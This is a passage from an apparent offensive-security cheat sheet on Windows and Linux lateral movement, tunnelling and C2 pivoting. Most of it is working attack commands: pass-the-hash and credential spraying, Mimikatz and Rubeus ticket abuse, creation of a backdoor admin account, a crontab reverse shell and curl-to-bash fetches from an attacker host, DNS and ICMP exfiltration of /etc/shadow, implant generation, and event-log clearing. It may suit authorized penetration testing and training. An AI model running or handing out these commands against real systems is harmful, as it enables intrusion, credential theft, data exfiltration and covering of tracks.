║ wmiexec               ║ 135 + high  ║ Admin, WMI      ║ █████    MED        ║
║ WinRM/evil-winrm      ║ 5985/5986   ║ RM Users group  ║ ████     MED        ║
║ RDP                   ║ 3389        ║ RDP Users group ║ ████     MED        ║
║ DCOM                  ║ 135 + high  ║ Admin           ║ ██       LOW-MED    ║
║ Pass-the-Hash         ║ various     ║ NTLM hash       ║ ████     MED        ║
║ Pass-the-Ticket       ║ Kerberos    ║ TGT/TGS         ║ ██       LOW        ║
╚═══════════════════════╩═════════════╩═════════════════╩═════════════════════╝
```

---

### 8.1 PsExec / SMB Execution

**OS:** Windows target from Linux/Windows attacker  
**When:** Admin creds available; port 445 open; shell needed  
**OPSEC:** Creates Windows Service (Event 7045); ADMIN$ accessed (Event 5140); extremely noisy

```bash
# ─────────────────────────────────────────────────────────────
# IMPACKET PSEXEC (from Linux — most common)
# ─────────────────────────────────────────────────────────────
impacket-psexec domain/user:'password'@target.host
impacket-psexec domain/user:'password'@target.host cmd.exe
impacket-psexec -hashes :NTLMhash domain/user@target.host

# ─────────────────────────────────────────────────────────────
# SMBEXEC — quieter, no binary drop
# Uses cmd.exe service for execution (no uploaded file)
# ─────────────────────────────────────────────────────────────
impacket-smbexec domain/user:'password'@target.host
impacket-smbexec -hashes :NTLMhash domain/user@target.host

# ─────────────────────────────────────────────────────────────
# WMIEXEC — WMI-based, no service creation
# ─────────────────────────────────────────────────────────────
impacket-wmiexec domain/user:'password'@target.host
impacket-wmiexec domain/user:'password'@target.host 'ipconfig /all'
impacket-wmiexec -hashes :NTLMhash domain/user@target.host

# ─────────────────────────────────────────────────────────────
# CRACKMAPEXEC
# ─────────────────────────────────────────────────────────────
crackmapexec smb target.host -u user -p 'password' -x 'whoami /all'
crackmapexec smb target.host -u user -p 'password' -X 'Get-Process'  # PowerShell
crackmapexec smb 10.10.10.0/24 -u admin -H :NTLMhash --exec-method smbexec

# ─────────────────────────────────────────────────────────────
# SPRAY — find where creds work
# ─────────────────────────────────────────────────────────────
crackmapexec smb 10.10.10.0/24 -u admin -p 'Password1' --continue-on-success
crackmapexec smb 10.10.10.0/24 -u admin -H :NTLMhash
```

---

### 8.2 WinRM / Evil-WinRM

**OS:** Windows target; Linux or Windows attacker  
**When:** Port 5985/5986 open; user in Remote Management Users or Administrators  
**OPSEC:** WinRM operational log; Security 4624 Type 3; less noisy than PsExec

```bash
# evil-winrm — recommended (upload/download/script loading)
evil-winrm -i target.host -u user -p 'Password1'
evil-winrm -i target.host -u user -H NTLMhash          # Pass-the-Hash
evil-winrm -i target.host -u user -p 'pass' -S         # SSL (port 5986)

# In evil-winrm session:
upload /local/path/Rubeus.exe C:\Windows\Temp\Rubeus.exe
download C:\Users\admin\Desktop\flag.txt /tmp/flag.txt

# Load PowerShell scripts from local directory (in-memory)
evil-winrm -i target -u user -p pass -s /opt/powersploit/
# In session: PowerView functions now available
Get-DomainUser -SPN       # Kerberoastable users
Find-LocalAdminAccess     # Where are you local admin?

# Native PowerShell remoting (from Windows foothold)
$cred = Get-Credential
Enter-PSSession -ComputerName target.host -Credential $cred
Invoke-Command -ComputerName target.host -Credential $cred -ScriptBlock { whoami; hostname }

# One-liner remote execution
Invoke-Command -ComputerName target -ScriptBlock { IEX (IRM http://attacker/payload.ps1) }
```

---

### 8.3 RDP Lateral Movement

**OS:** Windows target  
**When:** Port 3389 open; valid credentials; GUI needed or tunneled in  
**OPSEC:** Security 4624 Type 10; TerminalServices-LocalSessionManager; very visible

```bash
# ─────────────────────────────────────────────────────────────
# LINUX → WINDOWS RDP (xfreerdp)
# ─────────────────────────────────────────────────────────────
xfreerdp /v:target.host /u:domain\\user /p:'Password1' /cert:ignore
xfreerdp /v:target.host /u:user /pth:NTLMhash /cert:ignore    # PTH (RestrictedAdmin mode)
xfreerdp /v:target.host /u:user /p:'pass' /cert:ignore /drive:share,/tmp  # Share folder

# Via tunnel (Ligolo/proxychains)
xfreerdp /v:10.10.10.20 /u:admin /p:'pass' /cert:ignore

# ─────────────────────────────────────────────────────────────
# ENABLE RESTRICTED ADMIN (allows PTH over RDP)
# Run as SYSTEM or Domain Admin on target
# ─────────────────────────────────────────────────────────────
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f

# ─────────────────────────────────────────────────────────────
# SESSION HIJACKING (requires SYSTEM)
# No password needed — stealth lateral to another user's session
# ─────────────────────────────────────────────────────────────
query user                             # List sessions and IDs
tscon <session_id> /dest:console       # Hijack session
tscon <session_id> /dest:rdp-tcp#0     # Attach to RDP

# With PsExec running as SYSTEM:
PsExec.exe -s cmd.exe /c "tscon 2 /dest:console"
```

---

### 8.4 Pass-the-Hash (PtH)

**OS:** Windows target; Linux/Windows attacker  
**When:** Have NTLM hash (from secretsdump, Mimikatz, etc.) — no cleartext needed  
**Why:** NTLM authentication uses hash directly — hash IS the credential  
**OPSEC:** Event 4624 Type 3 NtLmSsp; Defender/EDR detects Mimikatz PTH

```
PASS-THE-HASH FLOW

  [ATTACKER]                              [TARGET]
  Has NTLMhash for 'admin'
       │
       │  NTLM Auth (Type 3 msg)
       │  Challenge: random_nonce
       │  Response:  NTLM(hash, nonce) ──▶ WinAuth validates ──▶ ACCESS GRANTED
       │                                   (never needs plaintext)
```

```bash
# CrackMapExec — spray and execute
crackmapexec smb 10.10.10.0/24 -u admin -H :NTLMhash
crackmapexec smb target.host -u admin -H :NTLMhash -x 'net localgroup administrators'
crackmapexec winrm target.host -u admin -H :NTLMhash -x 'whoami'

# Impacket tools (all accept -hashes LM:NT — use :NTLMhash with empty LM)
impacket-psexec -hashes :NTLMhash domain/admin@target.host
impacket-wmiexec -hashes :NTLMhash domain/admin@target.host 'net user'
impacket-secretsdump -hashes :NTLMhash domain/admin@target.host  # Dump more hashes
impacket-smbclient -hashes :NTLMhash domain/admin@target.host    # SMB shell

# evil-winrm PTH
evil-winrm -i target.host -u admin -H NTLMhash

# Mimikatz (from Windows foothold)
privilege::debug
sekurlsa::pth /user:admin /domain:corp.local /ntlm:NTLMhash /run:powershell.exe

# xfreerdp PTH (needs RestrictedAdmin enabled on target)
xfreerdp /v:target.host /u:admin /pth:NTLMhash /cert:ignore
```

---

### 8.5 Pass-the-Ticket (PtT) / Overpass-the-Hash

**When:** Domain environment; have Kerberos ticket (TGT or TGS); lateral to Kerb services  
**OPSEC:** Kerberos tickets appear legitimate; harder to detect than PTH; monitor Event 4768/4769

```
KERBEROS AUTHENTICATION FLOW (know this before abusing it)

  [CLIENT]           [KDC/DC]            [SERVICE]
     │── AS-REQ ──▶│                │
     │◀── TGT ────│  (encrypted    │
     │             │  w/ krbtgt)   │
     │── TGS-REQ ─▶│(presents TGT) │
     │◀── TGS ────│                │
     │                   │── AP-REQ + TGS ──▶│
     │                   │◀── AP-REP ────────│ ACCESS GRANTED
  
  PtT: inject existing TGT/TGS → skip AS-REQ / TGS-REQ
  OPtH: NTLM hash → request TGT (AS-REQ) → inject TGT (skip password)
```

```powershell
# ─────────────────────────────────────────────────────────────
# RUBEUS (Windows — in-memory, preferred)
# ─────────────────────────────────────────────────────────────

# Overpass-the-Hash: hash → TGT → inject
Rubeus.exe asktgt /user:admin /rc4:NTLMhash /ptt
Rubeus.exe asktgt /user:admin /aes256:AES256hash /ptt  # AES (quieter)

# Pass-the-Ticket: inject existing .kirbi
Rubeus.exe ptt /ticket:C:\ticket.kirbi
Rubeus.exe ptt /ticket:base64encodedticket==

# Dump tickets from memory
Rubeus.exe triage      # List all tickets
Rubeus.exe dump /luid:0x3e7 /service:krbtgt  # Dump TGT

# Kerberoasting → crack → PTH/PTT
Rubeus.exe kerberoast /format:hashcat /outfile:hashes.txt

# S4U2Self / Constrained Delegation abuse
Rubeus.exe s4u /user:svc_account /rc4:hash /impersonateuser:Administrator /msdsspn:cifs/target

# ─────────────────────────────────────────────────────────────
# MIMIKATZ (Windows)
# ─────────────────────────────────────────────────────────────
kerberos::list                     # List current tickets
kerberos::ptt ticket.kirbi         # Inject ticket
kerberos::purge                    # Clear tickets

# ─────────────────────────────────────────────────────────────
# IMPACKET (from Linux)
# ─────────────────────────────────────────────────────────────
# Request TGT
impacket-getTGT corp.local/admin:'Password1'
impacket-getTGT -hashes :NTLMhash corp.local/admin

# Use ticket
export KRB5CCNAME=admin.ccache
impacket-wmiexec -k -no-pass corp.local/admin@target.host
impacket-psexec -k -no-pass corp.local/admin@target.host

# Get service ticket
impacket-getST -spn cifs/target.host corp.local/user:'pass'
export KRB5CCNAME=user@cifs_target.ccache
impacket-secretsdump -k -no-pass corp.local/user@target.host
```

---

### 8.6 DCOM Lateral Movement

**OS:** Windows — requires local admin on target  
**When:** SMB/WMI monitored; need stealthy execution using COM objects  
**OPSEC:** Uses port 135 (DCOM) + random high ports; no service creation; harder to detect

```powershell
# ─────────────────────────────────────────────────────────────
# MMC20.Application
# ─────────────────────────────────────────────────────────────
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","target.host"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c powershell -enc BASE64PAYLOAD","7")

# ─────────────────────────────────────────────────────────────
# ShellWindows
# ─────────────────────────────────────────────────────────────
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","target.host"))
$item = $com.Item()
$item.Document.Application.ShellExecute("cmd.exe","/c payload.exe","C:\Windows\System32",$null,0)

# ─────────────────────────────────────────────────────────────
# ShellBrowserWindow
# ─────────────────────────────────────────────────────────────
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880","target.host"))
$com.Document.Application.ShellExecute("cmd.exe","/c payload.exe","C:\Windows\System32",$null,0)

# ─────────────────────────────────────────────────────────────
# IMPACKET dcomexec (from Linux)
# ─────────────────────────────────────────────────────────────
impacket-dcomexec domain/user:'pass'@target.host 'whoami' -object MMC20
impacket-dcomexec domain/user:'pass'@target.host 'powershell -enc BASE64' -object ShellBrowserWindow
```

---

### 8.7 Token Impersonation

**When:** Local admin on current host; want to impersonate Domain Admin token in memory  
**OPSEC:** Mimikatz token commands heavily signatured; use in-memory loading

```powershell
# Check for impersonatable tokens (Meterpreter)
use incognito
list_tokens -u
impersonate_token "CORP\\DomainAdmin"

# Mimikatz token abuse
privilege::debug
token::elevate                        # Impersonate SYSTEM
token::elevate /domainadmin           # Hunt for DA token
token::list                           # List available tokens

# PrintSpoofer (SeImpersonatePrivilege → SYSTEM)
PrintSpoofer.exe -i -c "cmd.exe"
PrintSpoofer.exe -c "powershell -enc BASE64"

# GodPotato (SeImpersonatePrivilege → SYSTEM — newer)
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c net user hacker P@ss123 /add && net localgroup administrators hacker /add"

# SweetPotato
SweetPotato.exe -a "cmd /c whoami"
```

---

## §9 — LATERAL MOVEMENT: LINUX

### 9.1 SSH Key Hunting & Reuse

**When:** Immediately after getting shell — SSH keys found on compromised host  
**Why:** SSH keys often reused across infrastructure; found on dev boxes reach prod servers

```bash
# ─────────────────────────────────────────────────────────────
# ENUMERATE SSH KEYS
# ─────────────────────────────────────────────────────────────
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" -o -name "*.pem" 2>/dev/null
find /home /root /etc /opt /var -name "authorized_keys" 2>/dev/null
find / -name "*.ppk" 2>/dev/null                   # PuTTY private keys

# Examine known_hosts for pivot targets
cat ~/.ssh/known_hosts
find /home /root -name "known_hosts" 2>/dev/null -exec cat {} \;
# known_hosts reveals other hosts the user has SSH'd to — key target list

# Read SSH config for usernames + hosts
cat ~/.ssh/config
find /home /root -name "config" -path "*/.ssh/*" 2>/dev/null -exec cat {} \;

# ─────────────────────────────────────────────────────────────
# USE FOUND KEYS
# ─────────────────────────────────────────────────────────────
chmod 600 found_id_rsa
ssh -i found_id_rsa root@10.10.10.5
ssh -i found_id_rsa -o StrictHostKeyChecking=no user@10.10.10.5

# Spray key against subnet
for ip in $(seq 1 254); do
  ssh -i found_id_rsa \
      -o ConnectTimeout=2 \
      -o StrictHostKeyChecking=no \
      -o BatchMode=yes \
      root@10.10.10.$ip 'id && hostname' 2>/dev/null \
      && echo "[HIT] 10.10.10.$ip"
done

# ─────────────────────────────────────────────────────────────
# CRACK ENCRYPTED KEYS
# ─────────────────────────────────────────────────────────────
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
hashcat -m 22921 id_rsa.hash /usr/share/wordlists/rockyou.txt  # OpenSSH private key
```

---

### 9.2 Credential Discovery & Reuse

```bash
# ─────────────────────────────────────────────────────────────
# HUNT CREDENTIALS IN FILES
# ─────────────────────────────────────────────────────────────
# Config files
grep -r -i "password\|passwd\|secret\|token\|api_key\|credential" \
    /etc /home /opt /var/www --include="*.conf" --include="*.cfg" \
    --include="*.env" --include="*.yml" --include="*.yaml" \
    --include="*.php" --include="*.py" --include="*.rb" 2>/dev/null

# Shell history
cat ~/.bash_history
cat ~/.zsh_history
find /home /root -name ".*_history" 2>/dev/null -exec cat {} \;

# Environment variables (may contain secrets in containers/cloud)
env | grep -iE "pass|key|secret|token|api|credential"
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -i "pass\|key\|token"

# .env files (dev common)
find / -name ".env" 2>/dev/null -exec cat {} \;
find / -name "*.env" 2>/dev/null -exec cat {} \;

# Database config files
find / -name "wp-config.php" -o -name "database.yml" -o -name "settings.py" \
    -o -name "application.properties" 2>/dev/null -exec cat {} \;

# ─────────────────────────────────────────────────────────────
# SPRAY FOUND CREDS
# ─────────────────────────────────────────────────────────────
hydra -L users.txt -P passwords.txt ssh://10.10.10.0/24
hydra -l root -P /usr/share/wordlists/rockyou.txt 10.10.10.5 ssh -t 4

crackmapexec ssh 10.10.10.0/24 -u users.txt -p passwords.txt --continue-on-success
crackmapexec ssh 10.10.10.0/24 -u admin -p 'FoundPassword'
```

---

### 9.3 NFS Share Exploitation

**When:** NFS exports discovered; root squashing disabled  
**Why:** No-root-squash allows mounting as root and creating SUID binaries

```bash
# Enumerate NFS
showmount -e target.host
nmap -p 111,2049 --script nfs-showmount,nfs-ls,nfs-statfs target.host

# Mount share
mount -t nfs target.host:/export /mnt/nfs -o nolock
mount -t nfs -o vers=3 target.host:/home /mnt/home
mount -t nfs4 target.host:/data /mnt/data

# Check permissions
ls -la /mnt/nfs

# NO_ROOT_SQUASH EXPLOIT (if mounted as root, SUID persists)
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash
# On target: /nfs_path/bash -p
# Result: root shell on target

# Alternative: add SSH key to root's authorized_keys via NFS
echo "$(cat ~/.ssh/id_rsa.pub)" >> /mnt/nfs/root/.ssh/authorized_keys
ssh -i ~/.ssh/id_rsa root@target.host
```

---

### 9.4 Linux Privilege Escalation for Lateral

**When:** Low-priv shell; need root before pivoting deeper

```bash
# Quick PE vectors
sudo -l                               # Sudo permissions (check GTFOBins)
find / -perm -4000 -type f 2>/dev/null  # SUID binaries
getcap -r / 2>/dev/null               # Capabilities
cat /etc/crontab; ls /etc/cron*       # Cron jobs
ps auxf                               # Running processes (look for root procs)
ss -tulnp                             # Local services running as root

# LinPEAS / LinEnum
curl -sL http://attacker.host/linpeas.sh | bash
wget -qO- http://attacker.host/LinEnum.sh | bash

# GTFOBins examples (https://gtfobins.github.io)
# sudo vim: sudo vim -c ':!/bin/bash'
# sudo python: sudo python3 -c 'import pty;pty.spawn("/bin/bash")'
# SUID find: find / -exec /bin/bash -p \; -quit
# cap_setuid python: python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Writable /etc/passwd
echo 'ghost::0:0:root:/root:/bin/bash' >> /etc/passwd
su ghost                              # Root shell, no password

# Writable crontab (add reverse shell)
echo "* * * * * root bash -i >& /dev/tcp/attacker.host/4444 0>&1" >> /etc/crontab
```

---

## §10 — C2 TRAFFIC TUNNELING & EVASION

### Egress Protocol Decision Tree

```
                    ┌─────────────────────────────┐
                    │   What traffic is ALLOWED    │
                    │   outbound from pivot host?  │
                    └──────────────┬──────────────┘
                                   │
          ┌────────────────────────┼──────────────────────────┐
          ▼                        ▼                          ▼
       SSH (22)             HTTP/HTTPS (80/443)          DNS ONLY (53)
          │                        │                          │
          ▼                        ▼                          ▼
   SSH -D / -L / -R          CHISEL / Ligolo           dnscat2 / iodine
   sshuttle                  rpivot / Tunna             DNS TXT tunnel
   SSH ProxyJump             C2 HTTP profile            dnschef proxy
          │                        │                          │
          └──────────────┬─────────┘                ┌────────┘
                         │                          │
                    ┌────▼───────┐         ┌────────▼────────┐
                    │ICMP ONLY   │         │ NOTHING ALLOWED │
                    └────────────┘         └─────────────────┘
                    ptunnel-ng                Consider: out-of-band
                    icmpsh                   physical access, supply
                    ping tunnel              chain attacks
```

---

### 10.1 DNS Tunneling

**OS:** Linux / Windows  
**When:** Only DNS (UDP 53) allowed outbound — extremely restricted environments  
**OPSEC:** High DNS query volume is detectable; use slow/jittered rates; blend domain with legit

```bash
# ─────────────────────────────────────────────────────────────
# DNSCAT2 — full C2 over DNS
# Requires: DNS domain with NS record pointing to your server
# ─────────────────────────────────────────────────────────────

# Server (attacker — needs public DNS server or delegation)
gem install dnscat2
ruby ./dnscat2.rb --dns domain=tunnel.yourdomain.com --no-cache
ruby ./dnscat2.rb --dns "domain=tunnel.yourdomain.com,host=0.0.0.0"

# Client (pivot host — Linux)
./dnscat tunnel.yourdomain.com

# Client (Windows)
.\dnscat2-v0.07-client-win32.exe tunnel.yourdomain.com

# dnscat2 console commands
dnscat2> session -i 1          # Attach to session
command (session 1)> shell     # Get shell
command (session 1)> exec cmd.exe  # Windows shell

# ─────────────────────────────────────────────────────────────
# IODINE — IP-over-DNS
# Requires: NS delegation for subdomain
# ─────────────────────────────────────────────────────────────

# Server:  iodined -f -c -P password 10.0.0.1 dns.yourdomain.com
# Client:  iodine -f -P password dns.yourdomain.com
# Result:  tunnel NIC on both ends; SSH into 10.0.0.1

# ─────────────────────────────────────────────────────────────
# MANUAL DNS EXFIL (no tools)
# ─────────────────────────────────────────────────────────────
data=$(cat /etc/passwd | base64 | tr -d '\n')
for chunk in $(echo "$data" | fold -w 50); do
  dig "${chunk}.exfil.yourdomain.com" @attacker.host
  sleep 0.5
done
# Collect on attacker: tcpdump -i eth0 port 53 -w dns_exfil.pcap
```

---

### 10.2 ICMP Tunneling

**When:** Only ICMP (ping) allowed through firewall  
**OPSEC:** Unusual ICMP data size/frequency detectable; keep payload small

```bash
# ptunnel-ng — TCP over ICMP
# Server (attacker): sudo ptunnel-ng
# Client (pivot):    sudo ptunnel-ng -p attacker.host -lp 8080 -da target.host -dp 80
# Usage:             curl http://127.0.0.1:8080  → hits target:80

# icmpsh — ICMP reverse shell
# Attacker:
sysctl -w net.ipv4.icmp_echo_ignore_all=1
python icmpsh_m.py ATTACKER_IP VICTIM_IP

# Victim (Windows):
icmpsh.exe -t ATTACKER_IP

# ICMP exfil one-liner (Linux, manual)
data=$(cat /etc/shadow | base64)
ping -c 1 -p $(echo $data | cut -c1-16 | xxd -p) attacker.host
```

---

### 10.3 HTTP/HTTPS Tunneling

```bash
# ─────────────────────────────────────────────────────────────
# RPIVOT — SOCKS4 over HTTP (Python)
# ─────────────────────────────────────────────────────────────
# Server (attacker):
python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080

# Client (pivot):
python client.py --server-ip attacker.host --server-port 9999

# Through corporate proxy:
python client.py --server-ip attacker.host --server-port 9999 \
    --ntlm-proxy-ip proxy.corp.com --ntlm-proxy-port 8080 \
    --username CORP\\user --password 'Password1'

# ─────────────────────────────────────────────────────────────
# TUNNA — wrap TCP in HTTP (requires webshell deployment)
# ─────────────────────────────────────────────────────────────
# Deploy webshell.php or webshell.aspx to pivot web server
# Client: python proxy.py -u http://target.host/webshell.php -l 4444 -r 3389 -v

# ─────────────────────────────────────────────────────────────
# REVSOCKS
# ─────────────────────────────────────────────────────────────
# Server: ./revsocks -listen :8080 -socks 127.0.0.1:1080 -pass S3cr3t
# Client: ./revsocks -connect attacker.host:8080 -pass S3cr3t
```

---

## §11 — METASPLOIT PIVOTING & ROUTING

**OS:** Linux / Windows targets via Meterpreter  
**When:** Active Meterpreter session; need to route further into network

```
METASPLOIT ROUTING DIAGRAM

  [ATTACKER]         [METERPRETER SESSION 1]      [INTERNAL NET]
  MSF Console        Pivot Host (192.168.1.10)     10.10.10.0/24
      │                        │                         │
      │  route add             │                         │
      │  10.10.10.0/24         │  MSF auto-routes        │
      │  via session 1 ────────┼────────────────────────▶│
      │                        │                         │
      │  SOCKS proxy :1080 ────┼─── proxychains ────────▶│
      │                        │                         │
      │  exploit new hosts ────┼─────────────────────────▶│
      │  (bind payload since   │
      │  behind NAT)           │
```

```bash
# In msfconsole after getting Meterpreter session:

# ─────────────────────────────────────────────────────────────
# AUTO-ROUTE (easiest)
# ─────────────────────────────────────────────────────────────
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 10.10.10.0/24    # Optional — auto-detects if blank
run

# Or directly in session:
run autoroute -s 10.10.10.0/24
run autoroute -p                # Print routes

# Manually in msf console
route add 10.10.10.0/24 1       # Add route via session 1
route add 192.168.1.0/24 1
route print
route flush                      # Remove all routes

# ─────────────────────────────────────────────────────────────
# SOCKS PROXY through Metasploit
# ─────────────────────────────────────────────────────────────
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
run -j

# /etc/proxychains4.conf: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 10.10.10.0/24

# ─────────────────────────────────────────────────────────────
# PORT FORWARDING via Meterpreter
# ─────────────────────────────────────────────────────────────
portfwd add -l 8080 -p 80 -r 10.10.10.5      # local:8080 → internal:80
portfwd add -l 3389 -p 3389 -r 10.10.10.20   # local:3389 → internal RDP
portfwd list
portfwd delete -l 8080

# ─────────────────────────────────────────────────────────────
# PIVOT EXPLOIT — attack second host through session
# ─────────────────────────────────────────────────────────────
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.10.10.20
# IMPORTANT: use bind_tcp not reverse_tcp (can't reach you from internal)
set PAYLOAD windows/x64/meterpreter/bind_tcp
set RHOST 10.10.10.20
run

# ─────────────────────────────────────────────────────────────
# NETWORK SCAN through Meterpreter
# ─────────────────────────────────────────────────────────────
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.10.10.0/24
set PORTS 22,80,443,445,3389,5985,8080
run
```

---

## §12 — MODERN C2 PIVOT TECHNIQUES

### 12.1 Sliver C2 Pivoting

**OS:** Linux / Windows agents

```bash
# ─────────────────────────────────────────────────────────────
# GENERATE IMPLANTS
# ─────────────────────────────────────────────────────────────
sliver > generate --mtls attacker.host:8888 --os linux --arch amd64 --name pivot1
sliver > generate --http attacker.host --os windows --arch amd64 --format exe --name win_implant

# ─────────────────────────────────────────────────────────────
# NAMED PIPE PIVOT (agent → agent, no direct C2 needed from internal)
# ─────────────────────────────────────────────────────────────

# On external agent (already connected):
sliver (pivot1) > pivots named-pipe --bind pivot-pipe-1

# Generate internal agent that connects to external agent via pipe:
sliver > generate --named-pipe //pivot_host/pipe/pivot-pipe-1 --os windows --name internal1

# ─────────────────────────────────────────────────────────────
# SOCKS5 PROXY THROUGH SESSION
# ─────────────────────────────────────────────────────────────
sliver (pivot1) > socks5 start -P 1080
# /etc/proxychains4.conf: socks5 127.0.0.1 1080
proxychains crackmapexec smb 10.10.10.0/24 -u admin -p 'Pass'

sliver (pivot1) > socks5 stop -P 1080

# ─────────────────────────────────────────────────────────────
# PORT FORWARDING
# ─────────────────────────────────────────────────────────────
sliver (pivot1) > portfwd add -r 10.10.10.5:80          # local random port → internal:80
sliver (pivot1) > portfwd add --bind 127.0.0.1:8080 -r 10.10.10.5:80
sliver (pivot1) > portfwd
sliver (pivot1) > portfwd rm <id>

# ─────────────────────────────────────────────────────────────
# WIRES — WireGuard VPN through implant
# ─────────────────────────────────────────────────────────────
sliver (pivot1) > wg-portfwd add -r 10.10.10.5:80 -l 1080
```

---

### 12.2 Havoc C2 Pivoting

```bash
# ─────────────────────────────────────────────────────────────
# SMB PIVOT LISTENER (internal agent chains to external)
# ─────────────────────────────────────────────────────────────
# Teamserver: Listeners → New → SMB Named Pipe
# Name your pipe, select external agent as parent

# ─────────────────────────────────────────────────────────────
# DEMON AGENT COMMANDS
# ─────────────────────────────────────────────────────────────
# In Havoc demon session:
rportfwd add <local_port> <target_ip> <target_port>
rportfwd list
rportfwd remove <id>

socks add <port>       # SOCKS5 proxy
socks list
socks remove <port>

# ─────────────────────────────────────────────────────────────
# COBALT STRIKE (reference)
# ─────────────────────────────────────────────────────────────
# Beacon commands:
socks 1080               # SOCKS4a proxy
socks stop
rportfwd 8080 10.10.10.5 80
rportfwd stop 8080
jump psexec target.host smb_listener    # SMB pivot lateral
jump winrm target.host http_listener    # WinRM lateral
spawn smb pivot_listener                # Named pipe C2 chain
```

---

## §13 — TOOL SELECTION QUICK REFERENCE

|Scenario|Recommended Tool|Notes|
|---|---|---|
|SSH available, need SOCKS|`ssh -D 1080` + proxychains|Fastest setup|
|SSH available, single port|`ssh -L local:target:port`|Clean, targeted|
|HTTP/HTTPS only outbound|Chisel `R:socks` over 443|TLS + auth|
|Need native routing (no proxychains)|Ligolo-ng TUN|Best for ops|
|Transparent subnet routing (Linux)|sshuttle|Easy, clean|
|Windows only, no tools|`netsh portproxy` + plink.exe|LOLBin approach|
|Meterpreter session active|`autoroute` + `socks_proxy`|Native MSF|
|DNS only egress|dnscat2 / iodine|Slow but functional|
|ICMP only egress|ptunnel-ng|Last resort|
|Multi-hop 3+ pivots|Ligolo-ng chain|or SSH ProxyJump|
|Quick one-shot relay (Linux)|`socat TCP-LISTEN:x,fork TCP:t:y`|No setup|
|SMB lateral (OPSEC low)|wmiexec.py / DCOM|No service create|
|SMB lateral (speed > stealth)|psexec.py / CME smb -x|Quick shell|
|Kerberos environment|Rubeus PtT / Impacket -k|Avoid NTLM noise|
|WinRM open + PTH|`evil-winrm -H`|File transfer built-in|
|Found NTLM hashes|CME -H spray first|Identify scope|
|Modern red team engagement|Sliver / Ligolo-ng combo|Full operational|

---

## §14 — OPSEC CONSIDERATIONS

### What Gets Logged — Know Your Footprint

|Action|Log Location|Event ID|
|---|---|---|
|SSH tunnel/login|`/var/log/auth.log` or `/var/log/secure`|syslog|
|PsExec execution|Windows System Log|7045 (service install)|
|PsExec remote|Windows Security|4624 Type 3, 5140 (share access)|
|WinRM connection|`Microsoft-Windows-WinRM/Operational`|4264/4265|
|RDP login|`TerminalServices-LocalSessionManager`|21, 22, 25|
|RDP security|Windows Security|4624 Type 10|
|WMI execution|`Microsoft-Windows-WMI-Activity/Operational`|5857-5861|
|DCOM execution|Security + DCOM event logs|4648 (explicit cred)|
|netsh portproxy|Registry: `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy`|Persistent|
|Pass-the-Hash|Windows Security|4624 Type 3 NtLmSsp|
|Pass-the-Ticket|Windows Security (DC)|4768 TGT, 4769 TGS|
|New process|Windows Security (if auditing on)|4688|
|Network connection|Sysmon Event Log (if deployed)|3 (network)|
|PowerShell execution|PowerShell Operational|4103, 4104 (Script Block)|
|Chisel (HTTP)|Web proxy/WAF logs|URL patterns|

---

### OPSEC Checklist

```
PRE-ENGAGEMENT CHECKS
─────────────────────
[ ] Identify AV/EDR on target:
    Windows: Get-MpPreference; Get-MpComputerStatus; sc query windefend
             tasklist | findstr -i "edr carbon sentinel crowdstrike"
    Linux:   ps aux | grep -iE "edr|av|defend|falcon|sentinel|cbdefense"

[ ] Identify logging/SIEM deployment:
    Windows: tasklist | findstr -i "splunk nxlog winlogbeat"
    Linux:   ps aux | grep -iE "splunk|logstash|filebeat|syslog"

[ ] Identify Sysmon deployment:
    sc query sysmon; sc query sysmon64; Get-Service Sysmon*

[ ] Know engagement time window — minimize dwell time

[ ] Confirm scope — subnets, hosts, engagement rules

DURING PIVOTING — REDUCE NOISE
──────────────────────────────
[ ] Use TLS/encrypted tunnels — never plaintext
    (Chisel --tls, Ligolo-ng self-cert, C2 over HTTPS)

[ ] Avoid mass scans through SOCKS proxies
    Single host: proxychains nmap -sT -Pn -p- 10.10.10.20  ✓
    /24 subnet:  proxychains nmap -sT --open -p 22,80,445,3389 10.10.10.0/24  ✓
    Full scan:   proxychains nmap -p- 10.10.10.0/24  ✗ TOO LOUD

[ ] Blend C2 timing — mimic business hours, add jitter

[ ] Use LOLBins before dropping custom tools

[ ] Use in-memory execution where possible (PowerShell, execute-assembly)

[ ] Randomize sleep/jitter on implants (15-45 sec with ±30% jitter typical)

[ ] Use named pipes over network sockets where possible (OPSEC)

CLEANUP CHECKLIST
─────────────────
[ ] Delete dropped binaries:
    Linux:   rm -f /tmp/tool; shred -u /tmp/tool
    Windows: del /f /q C:\Temp\tool.exe; Remove-Item -Force C:\Temp\tool.exe

[ ] Remove netsh portproxy rules:
    netsh interface portproxy show all
    netsh interface portproxy delete v4tov4 listenport=XXXX listenaddress=0.0.0.0

[ ] Remove firewall rules added during testing:
    netsh advfirewall firewall delete rule name="[rule name]"

[ ] Clear created services:
    sc \\target delete ServiceName

[ ] Remove SSH authorized_keys entries added during engagement

[ ] Remove cron jobs / scheduled tasks added for persistence

[ ] Kill tunnel processes:
    kill $(pgrep chisel); kill $(pgrep agent)
    Windows: Stop-Process -Name agent -Force

[ ] Clear Windows event logs (if in scope/authorized):
    wevtutil cl Security
    wevtutil cl System
    wevtutil cl "Microsoft-Windows-PowerShell/Operational"

[ ] Remove registry keys:
    HKLM\SYSTEM\CurrentControlSet\Services\PortProxy
